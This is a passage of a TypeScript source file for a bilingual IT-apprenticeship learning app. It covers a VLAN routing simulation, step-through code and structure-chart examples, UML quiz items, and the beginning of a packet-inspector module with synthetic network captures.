          de: `BLOCKIERT am 802.1Q-Trunk! ${src.label} und ${dst.label} sind zwar beide in VLAN ${srcVlan}, aber der Trunk zwischen SW1 und SW2 lässt VLAN ${srcVlan} nicht durch!`,
          en: `BLOCKED at 802.1Q Trunk! Both hosts are in VLAN ${srcVlan}, but VLAN ${srcVlan} is not allowed on the SW1–SW2 trunk!`,
        },
      };
    }

    const hops = src.switchId === dst.switchId
      ? [src.id, src.switchId, dst.id]
      : [src.id, src.switchId, dst.switchId, dst.id];
    if (src.switchId !== dst.switchId) {
      macLearning.push({ switchId: dst.switchId, mac: src.mac, port: 'Trunk0', vlan: srcVlan });
    }

    return {
      mode: 'ping',
      sourceHost: src,
      targetHost: dst,
      delivered: true,
      reachedHosts: [dst.id],
      usedRouter: false,
      vlanTagOnTrunk: src.switchId !== dst.switchId ? srcVlan : null,
      ttlStart: 64,
      ttlEnd: 64,
      hops,
      macLearning,
      explanation: {
        de: `Layer-2-Switching in VLAN ${srcVlan}: Direkte Zustellung ohne Router (TTL bleibt 64).${src.switchId !== dst.switchId ? ` Über den Trunk zwischen SW1 & SW2 trägt das Frame einen 4-Byte IEEE-802.1Q-Tag (VID=${srcVlan}).` : ''}`,
        en: `Layer-2 switching within VLAN ${srcVlan}: direct delivery without routing (TTL stays 64).${src.switchId !== dst.switchId ? ` Crosses trunk with 4-byte 802.1Q tag (VID=${srcVlan}).` : ''}`,
      },
    };
  }

  // Different VLAN -> requires Router-on-a-Stick (attached to SW1)
  if (!config.interVlanRoutingEnabled) {
    return {
      mode: 'ping',
      sourceHost: src,
      targetHost: dst,
      delivered: false,
      reachedHosts: [],
      usedRouter: false,
      vlanTagOnTrunk: null,
      ttlStart: 64,
      ttlEnd: 64,
      hops: [src.id, src.switchId],
      macLearning,
      explanation: {
        de: `VERWORFEN! ${src.label} (VLAN ${srcVlan}) und ${dst.label} (VLAN ${dstVlan}) liegen in verschiedenen Subnetzen, aber Inter-VLAN-Routing am Router R1 ist deaktiviert!`,
        en: `DROPPED! ${src.label} (VLAN ${srcVlan}) and ${dst.label} (VLAN ${dstVlan}) are in different VLANs, and Inter-VLAN routing on R1 is disabled!`,
      },
    };
  }

  // Check trunk path if source or destination is on SW2
  if (src.switchId === 'sw2' && !config.trunkAllowedVlans.includes(srcVlan)) {
    return {
      mode: 'ping',
      sourceHost: src,
      targetHost: dst,
      delivered: false,
      reachedHosts: [],
      usedRouter: false,
      vlanTagOnTrunk: null,
      ttlStart: 64,
      ttlEnd: 64,
      hops: [src.id, 'sw2'],
      macLearning,
      explanation: {
        de: `BLOCKIERT am Trunk! ${src.label} hängt an SW2, aber VLAN ${srcVlan} darf den Trunk zu SW1/Router R1 nicht passieren.`,
        en: `BLOCKED on trunk! ${src.label} is on SW2, but VLAN ${srcVlan} is blocked from reaching SW1/Router R1.`,
      },
    };
  }
  if (dst.switchId === 'sw2' && !config.trunkAllowedVlans.includes(dstVlan)) {
    return {
      mode: 'ping',
      sourceHost: src,
      targetHost: dst,
      delivered: false,
      reachedHosts: [],
      usedRouter: true,
      vlanTagOnTrunk: null,
      ttlStart: 64,
      ttlEnd: 63,
      hops: [src.id, src.switchId, ...(src.switchId === 'sw2' ? ['sw1'] : []), 'r1', 'sw1'],
      macLearning,
      explanation: {
        de: `Router R1 routet das Paket zwar von VLAN ${srcVlan} nach VLAN ${dstVlan} (TTL 64 → 63), aber am Trunk Richtung SW2 ist VLAN ${dstVlan} gesperrt!`,
        en: `Router R1 routes from VLAN ${srcVlan} to VLAN ${dstVlan} (TTL 64 → 63), but VLAN ${dstVlan} is blocked on the trunk to SW2!`,
      },
    };
  }

  const hops: string[] = [src.id, src.switchId];
  if (src.switchId === 'sw2') hops.push('sw1');
  hops.push('r1', 'sw1');
  if (dst.switchId === 'sw2') hops.push('sw2');
  hops.push(dst.id);

  return {
    mode: 'ping',
    sourceHost: src,
    targetHost: dst,
    delivered: true,
    reachedHosts: [dst.id],
    usedRouter: true,
    vlanTagOnTrunk: dstVlan,
    ttlStart: 64,
    ttlEnd: 63,
    hops,
    macLearning,
    explanation: {
      de: `Inter-VLAN-Routing erfolgreich! Das Paket geht per 802.1Q (VID=${srcVlan}) zum Router-on-a-Stick R1 (Subinterface eth0.${srcVlan}), wird auf Layer 3 geroutet (TTL 64 → 63, neue MAC-Header!) und über eth0.${dstVlan} an ${dst.label} zugestellt.`,
      en: `Inter-VLAN routing succeeded! Frame rides 802.1Q (VID=${srcVlan}) to Router-on-a-Stick R1, routes at Layer 3 (TTL 64 → 63, fresh L2 MAC headers), and exits eth0.${dstVlan} to ${dst.label}.`,
    },
  };
}

// ============================================================================
// 3. CODE, STRUKTOGRAMM & UML STEPPER ENGINE
// ============================================================================

export type CodeProgramId = 'discount_if' | 'password_while' | 'array_max' | 'bash_backup';

export interface CodeExecutionFrame {
  lineIndex: number;
  blockId: string;
  variables: Record<string, string | number | boolean>;
  changedVars: string[];
  output: string[];
  note: LocalizedText;
}

export interface CodeProgram {
  id: CodeProgramId;
  title: LocalizedText;
  languageLabel: string;
  codeLines: string[];
  struktogrammBlocks: { id: string; kind: 'seq' | 'branch' | 'loop' | 'branch_true' | 'branch_false'; label: string; indent: number }[];
  frames: CodeExecutionFrame[];
}

export const CODE_PROGRAMS: CodeProgram[] = [
  {
    id: 'discount_if',
    title: { de: 'Rabattstaffel (IF / ELIF / ELSE)', en: 'Discount Tiers (IF / ELIF / ELSE)' },
    languageLabel: 'Python + Struktogramm',
    codeLines: [
      'betrag = 1200',
      'rabatt = 0',
      'if betrag >= 2000:',
      '    rabatt = 10',
      'elif betrag >= 1000:',
      '    rabatt = 5',
      'endpreis = betrag * (1 - rabatt / 100)',
      'print(f"Endpreis: {endpreis} EUR")',
    ],
    struktogrammBlocks: [
      { id: 'b0', kind: 'seq', label: 'betrag = 1200  |  rabatt = 0', indent: 0 },
      { id: 'b1', kind: 'branch', label: 'betrag >= 2000 ?', indent: 0 },
      { id: 'b2', kind: 'branch_true', label: 'JA → rabatt = 10', indent: 1 },
      { id: 'b3', kind: 'branch_false', label: 'NEIN → betrag >= 1000 ? → JA: rabatt = 5', indent: 1 },
      { id: 'b4', kind: 'seq', label: 'endpreis = betrag * (1 - rabatt / 100)', indent: 0 },
      { id: 'b5', kind: 'seq', label: 'Ausgabe: endpreis', indent: 0 },
    ],
    frames: [
      { lineIndex: 0, blockId: 'b0', variables: { betrag: 1200 }, changedVars: ['betrag'], output: [], note: { de: 'Variable betrag wird mit 1200 initialisiert.', en: 'Initialize betrag = 1200.' } },
      { lineIndex: 1, blockId: 'b0', variables: { betrag: 1200, rabatt: 0 }, changedVars: ['rabatt'], output: [], note: { de: 'Startwert rabatt = 0 setzen (Standardfall).', en: 'Set default rabatt = 0.' } },
      { lineIndex: 2, blockId: 'b1', variables: { betrag: 1200, rabatt: 0 }, changedVars: [], output: [], note: { de: 'Prüfung 1200 >= 2000 → FALSCH! Der erste Zweig wird übersprungen.', en: 'Check 1200 >= 2000 → FALSE! Skip first branch.' } },
      { lineIndex: 4, blockId: 'b3', variables: { betrag: 1200, rabatt: 0 }, changedVars: [], output: [], note: { de: 'Prüfung elif 1200 >= 1000 → WAHR! Wir betreten diesen Zweig.', en: 'Check elif 1200 >= 1000 → TRUE! Enter branch.' } },
      { lineIndex: 5, blockId: 'b3', variables: { betrag: 1200, rabatt: 5 }, changedVars: ['rabatt'], output: [], note: { de: 'rabatt wird auf 5 (%) gesetzt.', en: 'rabatt is set to 5%.' } },
      { lineIndex: 6, blockId: 'b4', variables: { betrag: 1200, rabatt: 5, endpreis: 1140 }, changedVars: ['endpreis'], output: [], note: { de: 'Berechnung: 1200 × 0,95 = 1140 €.', en: 'Compute 1200 × 0.95 = 1140.' } },
      { lineIndex: 7, blockId: 'b5', variables: { betrag: 1200, rabatt: 5, endpreis: 1140 }, changedVars: [], output: ['Endpreis: 1140 EUR'], note: { de: 'Ausgabe auf der Konsole — Programm sauber beendet.', en: 'Print result and finish cleanly.' } },
    ],
  },
  {
    id: 'array_max',
    title: { de: 'Array-Maximum (FOR-Schleife)', en: 'Array Maximum (FOR Loop)' },
    languageLabel: 'Python + Struktogramm',
    codeLines: [
      'cpu_last = [42, 88, 65, 93]',
      'max_wert = cpu_last[0]',
      'for wert in cpu_last:',
      '    if wert > max_wert:',
      '        max_wert = wert',
      'print("Peak CPU:", max_wert)',
    ],
    struktogrammBlocks: [
      { id: 'a0', kind: 'seq', label: 'cpu_last = [42, 88, 65, 93]  |  max_wert = 42', indent: 0 },
      { id: 'a1', kind: 'loop', label: 'FÜR JEDES wert IN cpu_last', indent: 0 },
      { id: 'a2', kind: 'branch', label: 'wert > max_wert ?', indent: 1 },
      { id: 'a3', kind: 'branch_true', label: 'JA → max_wert = wert', indent: 2 },
      { id: 'a4', kind: 'seq', label: 'Ausgabe: Peak CPU', indent: 0 },
    ],
    frames: [
      { lineIndex: 0, blockId: 'a0', variables: { 'cpu_last': '[42, 88, 65, 93]' }, changedVars: ['cpu_last'], output: [], note: { de: 'Array mit 4 CPU-Messwerten (Indizes 0..3).', en: 'Array with 4 CPU load readings (indices 0..3).' } },
      { lineIndex: 1, blockId: 'a0', variables: { max_wert: 42 }, changedVars: ['max_wert'], output: [], note: { de: 'Wichtige IHK-Regel: max_wert mit erstem Element cpu_last[0] = 42 starten (funktioniert auch bei negativen Zahlen!).', en: 'Initialize max_wert to first element cpu_last[0] = 42.' } },
      { lineIndex: 2, blockId: 'a1', variables: { max_wert: 42, wert: 88 }, changedVars: ['wert'], output: [], note: { de: 'Nächstes Element: wert = 88. Prüfung 88 > 42 → WAHR!', en: 'Next element wert = 88. 88 > 42 is TRUE!' } },
      { lineIndex: 4, blockId: 'a3', variables: { max_wert: 88, wert: 88 }, changedVars: ['max_wert'], output: [], note: { de: 'Neues Maximum gespeichert: max_wert = 88.', en: 'Updated max_wert = 88.' } },
      { lineIndex: 3, blockId: 'a2', variables: { max_wert: 88, wert: 65 }, changedVars: ['wert'], output: [], note: { de: 'Element wert = 65. Prüfung 65 > 88 → FALSCH, max_wert bleibt 88.', en: 'wert = 65. 65 > 88 is FALSE, max_wert remains 88.' } },
      { lineIndex: 4, blockId: 'a3', variables: { max_wert: 93, wert: 93 }, changedVars: ['wert', 'max_wert'], output: [], note: { de: 'Letztes Element wert = 93 > 88 → neues Maximum = 93!', en: 'Last element 93 > 88 → new max_wert = 93!' } },
      { lineIndex: 5, blockId: 'a4', variables: { max_wert: 93 }, changedVars: [], output: ['Peak CPU: 93'], note: { de: 'Schleife fertig! Ausgabe: Peak CPU: 93.', en: 'Loop complete! Output: Peak CPU: 93.' } },
    ],
  },
  {
    id: 'password_while',
    title: { de: 'Login-Sperre (WHILE-Schleife)', en: 'Login Lockout (WHILE Loop)' },
    languageLabel: 'Pseudocode + Struktogramm',
    codeLines: [
      'versuche = 0',
      'gesperrt = False',
      'while versuche < 3:',
      '    versuche = versuche + 1',
      '    # Falsches Passwort simuliert',
      'if versuche == 3:',
      '    gesperrt = True',
    ],
    struktogrammBlocks: [
      { id: 'w0', kind: 'seq', label: 'versuche = 0  |  gesperrt = False', indent: 0 },
      { id: 'w1', kind: 'loop', label: 'SOLANGE versuche < 3 (kopfgesteuert)', indent: 0 },
      { id: 'w2', kind: 'seq', label: 'versuche = versuche + 1', indent: 1 },
      { id: 'w3', kind: 'branch', label: 'versuche == 3 ? → gesperrt = True', indent: 0 },
    ],
    frames: [
      { lineIndex: 0, blockId: 'w0', variables: { versuche: 0, gesperrt: false }, changedVars: ['versuche', 'gesperrt'], output: [], note: { de: 'Zähler startet bei 0, Konto noch entsperrt.', en: 'Counter starts at 0, account unlocked.' } },
      { lineIndex: 3, blockId: 'w2', variables: { versuche: 1, gesperrt: false }, changedVars: ['versuche'], output: ['Fehlversuch 1/3'], note: { de: '0 < 3 ist WAHR → 1. Fehlversuch gezählt.', en: '0 < 3 is TRUE → attempt 1 counted.' } },
      { lineIndex: 3, blockId: 'w2', variables: { versuche: 2, gesperrt: false }, changedVars: ['versuche'], output: ['Fehlversuch 1/3', 'Fehlversuch 2/3'], note: { de: '1 < 3 ist WAHR → 2. Fehlversuch gezählt.', en: '1 < 3 is TRUE → attempt 2 counted.' } },
      { lineIndex: 3, blockId: 'w2', variables: { versuche: 3, gesperrt: false }, changedVars: ['versuche'], output: ['Fehlversuch 1/3', 'Fehlversuch 2/3', 'Fehlversuch 3/3'], note: { de: '2 < 3 ist WAHR → 3. Fehlversuch gezählt.', en: '2 < 3 is TRUE → attempt 3 counted.' } },
      { lineIndex: 2, blockId: 'w1', variables: { versuche: 3, gesperrt: false }, changedVars: [], output: ['Fehlversuch 1/3', 'Fehlversuch 2/3', 'Fehlversuch 3/3'], note: { de: 'Prüfung 3 < 3 ist FALSCH! Schleife bricht sauber ab (kein Off-by-One!).', en: 'Check 3 < 3 is FALSE! Loop exits cleanly.' } },
      { lineIndex: 6, blockId: 'w3', variables: { versuche: 3, gesperrt: true }, changedVars: ['gesperrt'], output: ['Fehlversuch 1/3', 'Fehlversuch 2/3', 'Fehlversuch 3/3', 'Konto gesperrt!'], note: { de: 'Brute-Force-Schutz greift: gesperrt = True.', en: 'Brute-force protection triggers: locked = True.' } },
    ],
  },
  {
    id: 'bash_backup',
    title: { de: 'FISI Bash-Backup-Skript ($?)', en: 'FISI Bash Backup Script ($?)' },
    languageLabel: 'Linux Bash',
    codeLines: [
      '#!/bin/bash',
      'DATUM=$(date +%F)',
      'tar -czf /backup/etc-$DATUM.tar.gz /etc',
      'if [ $? -eq 0 ]; then',
      '    echo "$DATUM: Backup OK" >> /var/log/backup.log',
      'else',
      '    echo "$DATUM: FEHLER!" >> /var/log/backup.log',
      'fi',
    ],
    struktogrammBlocks: [
      { id: 'sh0', kind: 'seq', label: 'DATUM = aktuelles Datum (YYYY-MM-DD)', indent: 0 },
      { id: 'sh1', kind: 'seq', label: 'tar -czf Archiv erstellen', indent: 0 },
      { id: 'sh2', kind: 'branch', label: 'Exit-Code $? == 0 ?', indent: 0 },
      { id: 'sh3', kind: 'branch_true', label: 'JA → "Backup OK" an Log anhängen (>>)', indent: 1 },
    ],
    frames: [
      { lineIndex: 0, blockId: 'sh0', variables: { shell: '/bin/bash' }, changedVars: ['shell'], output: [], note: { de: 'Shebang (#!/bin/bash) teilt Linux mit, welcher Interpreter das Skript ausführt.', en: 'Shebang tells Linux to run the script with /bin/bash.' } },
      { lineIndex: 1, blockId: 'sh0', variables: { DATUM: '2026-12-12' }, changedVars: ['DATUM'], output: [], note: { de: 'Command Substitution $(date +%F) speichert das ISO-Datum in der Variable DATUM.', en: 'Command substitution stores ISO date in DATUM.' } },
      { lineIndex: 2, blockId: 'sh1', variables: { DATUM: '2026-12-12', '$?': 0 }, changedVars: ['$?'], output: ['Archiv /backup/etc-2026-12-12.tar.gz erstellt'], note: { de: 'tar packt und komprimiert /etc (-c erstellen, -z gzip, -f Datei). Exit-Code 0 = Erfolg!', en: 'tar creates gzip archive of /etc. Exit code 0 means success!' } },
      { lineIndex: 3, blockId: 'sh2', variables: { DATUM: '2026-12-12', '$?': 0 }, changedVars: [], output: ['Archiv /backup/etc-2026-12-12.tar.gz erstellt'], note: { de: '$? enthält immer den Rückgabewert des zuletzt ausgeführten Befehls (0 = OK, !=0 = Fehler).', en: '$? holds exit status of previous command (0 = OK).' } },
      { lineIndex: 4, blockId: 'sh3', variables: { DATUM: '2026-12-12', '$?': 0 }, changedVars: [], output: ['Archiv /backup/etc-2026-12-12.tar.gz erstellt', '>> /var/log/backup.log: 2026-12-12: Backup OK'], note: { de: 'Wichtig: >> hängt ans Log an! Ein einzelnes > würde die alten Log-Einträge löschen!', en: '>> appends to the log; single > would wipe previous logs!' } },
    ],
  },
];

export interface UmlElementInfo {
  id: string;
  label: string;
  badge: string;
  explanation: LocalizedText;
}

export interface UmlDiagramDef {
  id: 'usecase' | 'sequence' | 'class';
  title: LocalizedText;
  quizPrompt: LocalizedText;
  correctElementId: string;
  elements: UmlElementInfo[];
}

export const UML_DIAGRAMS: UmlDiagramDef[] = [
  {
    id: 'usecase',
    title: { de: 'Use-Case-Diagramm (Ticketsystem)', en: 'Use-Case Diagram (Ticketing)' },
    quizPrompt: { de: 'Prüfungs-Klick: Welches Element zeigt eine PFLICHT-Einbindung (läuft IMMER mit)?', en: 'Exam click: Which element marks a MANDATORY sub-use-case (always runs)?' },
    correctElementId: 'uc_include',
    elements: [
      { id: 'uc_actor', label: 'Akteur: Mitarbeiter', badge: 'Actor', explanation: { de: 'Akteure stehen immer AUSSERHALB der Systemgrenze — es können Menschen oder fremde IT-Systeme sein.', en: 'Actors sit OUTSIDE the system boundary (humans or external systems).' } },
      { id: 'uc_include', label: '<<include>> Benutzer anmelden', badge: '<<include>>', explanation: { de: 'PFLICHT-Beziehung! Pfeil zeigt VOM Basis-Use-Case ZUM eingebundenen Use-Case (ohne Login kein Ticket!).', en: 'Mandatory inclusion: arrow points FROM base use case TO included use case.' } },
      { id: 'uc_extend', label: '<<extend>> Screenshot anhängen', badge: '<<extend>>', explanation: { de: 'OPTIONALE Erweiterung! Pfeil zeigt VON der Erweiterung ZUM Basis-Use-Case (kann man machen, muss man nicht).', en: 'Optional extension: arrow points FROM extension TO base use case.' } },
    ],
  },
  {
    id: 'sequence',
    title: { de: 'Sequenzdiagramm (API-Login)', en: 'Sequence Diagram (API Login)' },
    quizPrompt: { de: 'Prüfungs-Klick: Welches Element kennzeichnet eine synchrone Antwort (Return-Pfeil)?', en: 'Exam click: Which element represents a return message?' },
    correctElementId: 'seq_return',
    elements: [
      { id: 'seq_lifeline', label: 'Lebenslinie (gestrichelt ↓)', badge: 'Lifeline', explanation: { de: 'Zeit läuft von OBEN nach UNTEN. Der schmale Balken darauf (Aktivierung) zeigt, wann das Objekt aktiv rechnet.', en: 'Time flows TOP to BOTTOM; activation bar shows active processing.' } },
      { id: 'seq_sync', label: 'Synchroner Aufruf (gefüllte Spitze ──▶)', badge: 'Sync Call', explanation: { de: 'Der Aufrufer wartet blockierend auf die Antwort (z. B. POST /login an den Auth-Server).', en: 'Caller waits until the callee responds.' } },
      { id: 'seq_return', label: 'Antwort / Return (gestrichelt ◀ - - -)', badge: 'Return', explanation: { de: 'Gestrichelter Pfeil zurück zum Aufrufer liefert das Ergebnis (z. B. HTTP 200 + JWT-Token).', en: 'Dashed arrow returns the result back to the caller.' } },
    ],
  },
  {
    id: 'class',
    title: { de: 'Klassendiagramm (Server & VMs)', en: 'Class Diagram (Host & VMs)' },
    quizPrompt: { de: 'Prüfungs-Klick: Welches Element zeigt eine Komposition (Existenzabhängigkeit: stirbt der Host, sterben die VMs)?', en: 'Exam click: Which element represents Composition (strong ownership)?' },
    correctElementId: 'cls_comp',
    elements: [
      { id: 'cls_vis', label: 'Sichtbarkeiten (+ public, - private, # protected)', badge: '+ / - / #', explanation: { de: 'Attribute sind meist - private (Datenkapselung!), Methoden nach außen + public.', en: 'Attributes are usually - private (encapsulation); public API methods use +.' } },
      { id: 'cls_comp', label: 'Komposition (gefüllte Raute ◆ 1 ── 0..*)', badge: '◆ 1..*', explanation: { de: 'Gefüllte Raute am Ganzen! Teile können ohne das Ganze nicht existieren (vs. leere Raute ◇ = Aggregation).', en: 'Filled diamond = strong ownership (parts die with whole); hollow diamond = aggregation.' } },
      { id: 'cls_inherit', label: 'Vererbung (leeres Dreieck ──▷)', badge: 'Vererbung', explanation: { de: 'Unterklasse (LinuxServer) erbt alle Attribute/Methoden der Oberklasse (Server) — Pfeil zeigt zur Oberklasse!', en: 'Subclass inherits from superclass — hollow triangle points to superclass!' } },
    ],
  },
];

// ============================================================================
// 4. WIRESHARK PACKET INSPECTOR ENGINE
// ============================================================================

export type WiresharkCaptureId = 'web_ok' | 'arp_gateway_fail' | 'syn_flood' | 'dns_nxdomain';

export interface WiresharkLayerField {
  name: string;
  value: string;
  explanation: LocalizedText;
  byteStart: number;
  byteEnd: number;
}

export interface WiresharkLayer {
  layerName: string;
  fields: WiresharkLayerField[];
}

export interface WiresharkPacket {
  no: number;
  time: string;
  src: string;
  dst: string;
  protocol: 'DNS' | 'TCP' | 'HTTP' | 'ARP';
  length: number;
  info: string;
  isAnomaly?: boolean;
  hexBytes: string[];
  asciiPreview: string;
  layers: WiresharkLayer[];
}

export interface WiresharkCapture {
  id: WiresharkCaptureId;
  title: LocalizedText;
  scenarioBrief: LocalizedText;
  detectiveTask: LocalizedText;
  anomalyPacketNo: number;
  diagnosisExplanation: LocalizedText;
  packets: WiresharkPacket[];
}

function makeHex(seedHex: string[]): string[] {
  const out = [...seedHex];
  while (out.length < 32) {
    out.push(((out.length * 19 + 42) % 256).toString(16).padStart(2, '0'));
  }
  return out.slice(0, 32);
}

export const WIRESHARK_CAPTURES: WiresharkCapture[] = [
  {
    id: 'web_ok',
    title: { de: '1. Gesunder Web-Aufruf (DNS + TCP + HTTP)', en: '1. Healthy Web Request (DNS + TCP + HTTP)' },
    scenarioBrief: {
      de: 'Referenz-Mitschnitt: Ein Client ruft intranet.firma.local auf. Perfekt, um Layer 2 → 3 → 4 → 7 im Hex-Dump zu verstehen.',
      en: 'Reference capture of a clean intranet lookup — inspect L2 → L3 → L4 → L7 fields and synchronized hex bytes.',
    },
    detectiveTask: {
      de: 'Aufgabe: Klicke auf das Paket, in dem der Webserver die HTML-Seite erfolgreich zurückliefert (HTTP 200 OK).',
      en: 'Task: Click the packet where the web server returns the HTML page successfully (HTTP 200 OK).',
    },
    anomalyPacketNo: 6,
    diagnosisExplanation: {
      de: 'Paket #6 (HTTP/1.1 200 OK) bestätigt den komplett erfolgreichen Ablauf: DNS-Auflösung (#1–2) → TCP-3-Way-Handshake (#3–5) → HTTP-Antwort (#6).',
      en: 'Packet #6 (HTTP 200 OK) confirms full end-to-end success after DNS (#1–2) and TCP handshake (#3–5).',
    },
    packets: [
      {
        no: 1, time: '0.0000', src: '192.168.10.21', dst: '192.168.10.2', protocol: 'DNS', length: 78,
        info: 'Standard query 0x4a12 A intranet.firma.local',
        hexBytes: makeHex(['00','50','56','aa','11','02','aa','bb','cc','11','22','33','08','00','45','00','00','40','c0','a8','0a','15','c0','a8','0a','02','d4','31','00','35','4a','12']),
        asciiPreview: '..PV......"3..E.@.........1.5J.',
        layers: [
          { layerName: 'Layer 2 · Ethernet II', fields: [
            { name: 'Destination MAC', value: '00:50:56:aa:11:02 (DNS-Server)', explanation: { de: 'Ziel-MAC im lokalen Subnetz (6 Bytes).', en: 'Local destination MAC (6 bytes).' }, byteStart: 0, byteEnd: 5 },
            { name: 'EtherType', value: '0x0800 (IPv4)', explanation: { de: 'Kennzeichnet IPv4 als Layer-3-Protokoll (0x86DD wäre IPv6, 0x0806 ARP).', en: 'Identifies IPv4 payload (0x86DD = IPv6, 0x0806 = ARP).' }, byteStart: 12, byteEnd: 13 },
          ]},
          { layerName: 'Layer 3 · IPv4', fields: [
            { name: 'Source IP', value: '192.168.10.21 (c0 a8 0a 15)', explanation: { de: 'Quell-IPv4-Adresse des Clients in Hex: 192=0xC0, 168=0xA8, 10=0x0A, 21=0x15.', en: 'Client IPv4 in hex: 192=0xC0, 168=0xA8, 10=0x0A, 21=0x15.' }, byteStart: 18, byteEnd: 21 },
            { name: 'Destination IP', value: '192.168.10.2 (c0 a8 0a 02)', explanation: { de: 'Interner Firmen-DNS-Server.', en: 'Internal corporate DNS server.' }, byteStart: 22, byteEnd: 25 },
          ]},
          { layerName: 'Layer 4/7 · UDP + DNS', fields: [
            { name: 'Dst Port', value: '53 (0x0035 · DNS)', explanation: { de: 'Standard-DNS-Anfragen laufen blitzschnell über UDP Port 53.', en: 'Standard DNS queries use UDP port 53.' }, byteStart: 28, byteEnd: 29 },
            { name: 'Query', value: 'A intranet.firma.local', explanation: { de: 'Fragt nach der IPv4-Adresse (A-Record).', en: 'Requests IPv4 address (A record).' }, byteStart: 30, byteEnd: 31 },
          ]},
        ],
      },
      {
        no: 2, time: '0.0014', src: '192.168.10.2', dst: '192.168.10.21', protocol: 'DNS', length: 94,
        info: 'Standard query response 0x4a12 A 192.168.10.50',
        hexBytes: makeHex(['aa','bb','cc','11','22','33','00','50','56','aa','11','02','08','00','45','00','00','50','c0','a8','0a','02','c0','a8','0a','15','00','35','d4','31','c0','a8']),
        asciiPreview: '...."3.PV.....E..P.......5.1..',
        layers: [
          { layerName: 'Layer 7 · DNS Response', fields: [
            { name: 'Answer A-Record', value: '192.168.10.50 (TTL 300s)', explanation: { de: 'Der DNS-Server liefert die IP des Webservers + 300 s Cache-Zeit.', en: 'DNS returns web server IP with 300s cache TTL.' }, byteStart: 30, byteEnd: 31 },
          ]},
        ],
      },
      {
        no: 3, time: '0.0020', src: '192.168.10.21', dst: '192.168.10.50', protocol: 'TCP', length: 66,
        info: '51420 → 80 [SYN] Seq=0 Win=64240 MSS=1460',
        hexBytes: makeHex(['00','50','56','aa','11','50','aa','bb','cc','11','22','33','08','00','45','00','00','34','c0','a8','0a','15','c0','a8','0a','32','c8','dc','00','50','00','02']),
        asciiPreview: '.PV..P...."3..E..4.......2...P..',
        layers: [
          { layerName: 'Layer 4 · TCP', fields: [
            { name: 'Dst Port', value: '80 (0x0050 · HTTP)', explanation: { de: 'Zielport 80 (HTTP).', en: 'Destination port 80 (HTTP).' }, byteStart: 28, byteEnd: 29 },
            { name: 'TCP Flags', value: '0x002 [SYN]', explanation: { de: 'Schritt 1 des TCP 3-Way-Handshakes.', en: 'Step 1 of TCP 3-way handshake.' }, byteStart: 30, byteEnd: 31 },
          ]},
        ],
      },
      {
        no: 4, time: '0.0024', src: '192.168.10.50', dst: '192.168.10.21', protocol: 'TCP', length: 66,
        info: '80 → 51420 [SYN, ACK] Seq=0 Ack=1',
        hexBytes: makeHex(['aa','bb','cc','11','22','33','00','50','56','aa','11','50','08','00','45','00','00','34','c0','a8','0a','32','c0','a8','0a','15','00','50','c8','dc','00','12']),
        asciiPreview: '...."3.PV..P..E..4...2.....P....',
        layers: [
          { layerName: 'Layer 4 · TCP', fields: [
            { name: 'TCP Flags', value: '0x012 [SYN, ACK]', explanation: { de: 'Schritt 2: Server bestätigt SYN und öffnet Rückkanal.', en: 'Step 2: Server confirms SYN.' }, byteStart: 30, byteEnd: 31 },
          ]},
        ],
      },
      {
        no: 5, time: '0.0026', src: '192.168.10.21', dst: '192.168.10.50', protocol: 'TCP', length: 54,
        info: '51420 → 80 [ACK] Seq=1 Ack=1',
        hexBytes: makeHex(['00','50','56','aa','11','50','aa','bb','cc','11','22','33','08','00','45','00','00','28','c0','a8','0a','15','c0','a8','0a','32','c8','dc','00','50','00','10']),
        asciiPreview: '.PV..P...."3..E..(.......2...P..',
        layers: [
          { layerName: 'Layer 4 · TCP', fields: [
            { name: 'TCP Flags', value: '0x010 [ACK]', explanation: { de: 'Schritt 3: Verbindung ESTABLISHED!', en: 'Step 3: Connection ESTABLISHED!' }, byteStart: 30, byteEnd: 31 },
          ]},
        ],
      },
      {
        no: 6, time: '0.0041', src: '192.168.10.50', dst: '192.168.10.21', protocol: 'HTTP', length: 412,
        info: 'HTTP/1.1 200 OK (text/html)',
        hexBytes: makeHex(['aa','bb','cc','11','22','33','00','50','56','aa','11','50','08','00','45','00','01','8e','c0','a8','0a','32','c0','a8','0a','15','48','54','54','50','32','30']),
        asciiPreview: '...."3.PV..P..E......2....HTTP20',
        layers: [
          { layerName: 'Layer 7 · HTTP', fields: [
            { name: 'Status Line', value: 'HTTP/1.1 200 OK', explanation: { de: '200 OK bedeutet erfolgreiche Auslieferung der angefragten Ressource.', en: '200 OK indicates successful page delivery.' }, byteStart: 26, byteEnd: 31 },
          ]},
        ],
      },
    ],
  },
  {
    id: 'arp_gateway_fail',
    title: { de: '2. Störung: Kein Internet (ARP-Timeout)', en: '2. Outage: No Internet (ARP Timeout)' },
    scenarioBrief: {
      de: 'Ticket P1: PC 192.168.10.44 kann im LAN drucken, aber keine einzige Website erreichen. Finde im Mitschnitt das Beweis-Paket!',
      en: 'P1 Ticket: PC 192.168.10.44 prints locally but cannot reach the Internet. Spot the root-cause packet!',
    },
    detectiveTask: {
      de: 'Detektiv-Aufgabe: Welches Paket zeigt, dass das Standardgateway (192.168.10.254) nicht existiert / nicht antwortet?',
      en: 'Detective task: Click the packet proving the configured default gateway (192.168.10.254) is unreachable!',
    },
    anomalyPacketNo: 2,
    diagnosisExplanation: {
      de: 'Treffer! Paket #2 & #3 zeigen unbeantwortete ARP-Broadcasts („Who has 192.168.10.254?“). Das echte Gateway liegt auf .1 — ein klassischer Tippfehler im Standardgateway!',
      en: 'Bullseye! Packets #2 & #3 show unanswered ARP broadcasts for 192.168.10.254 — classic wrong default gateway configuration (real gateway is .1)!',
    },
    packets: [
      {
        no: 1, time: '0.0000', src: '192.168.10.44', dst: '192.168.10.20', protocol: 'TCP', length: 66,
        info: '50112 → 9100 [SYN] (Lokaler Drucker OK)',
        hexBytes: makeHex(['00','11','22','33','44','20','aa','bb','cc','11','22','44','08','00','45','00','00','34','c0','a8','0a','2c','c0','a8','0a','14','c3','c0','23','8c','00','02']),
        asciiPreview: '.."3D ...."D..E..4...,....#...',
        layers: [
          { layerName: 'Layer 3/4 · Lokaler Druck', fields: [
            { name: 'Ziel', value: '192.168.10.20:9100 (selbes Subnetz)', explanation: { de: 'Im eigenen Subnetz braucht der PC kein Gateway.', en: 'Same-subnet traffic bypasses the gateway.' }, byteStart: 22, byteEnd: 25 },
          ]},
        ],
      },
      {
        no: 2, time: '0.1200', src: 'aa:bb:cc:11:22:44', dst: 'ff:ff:ff:ff:ff:ff', protocol: 'ARP', length: 42,
        isAnomaly: true,
        info: 'Who has 192.168.10.254? Tell 192.168.10.44 (NO REPLY)',
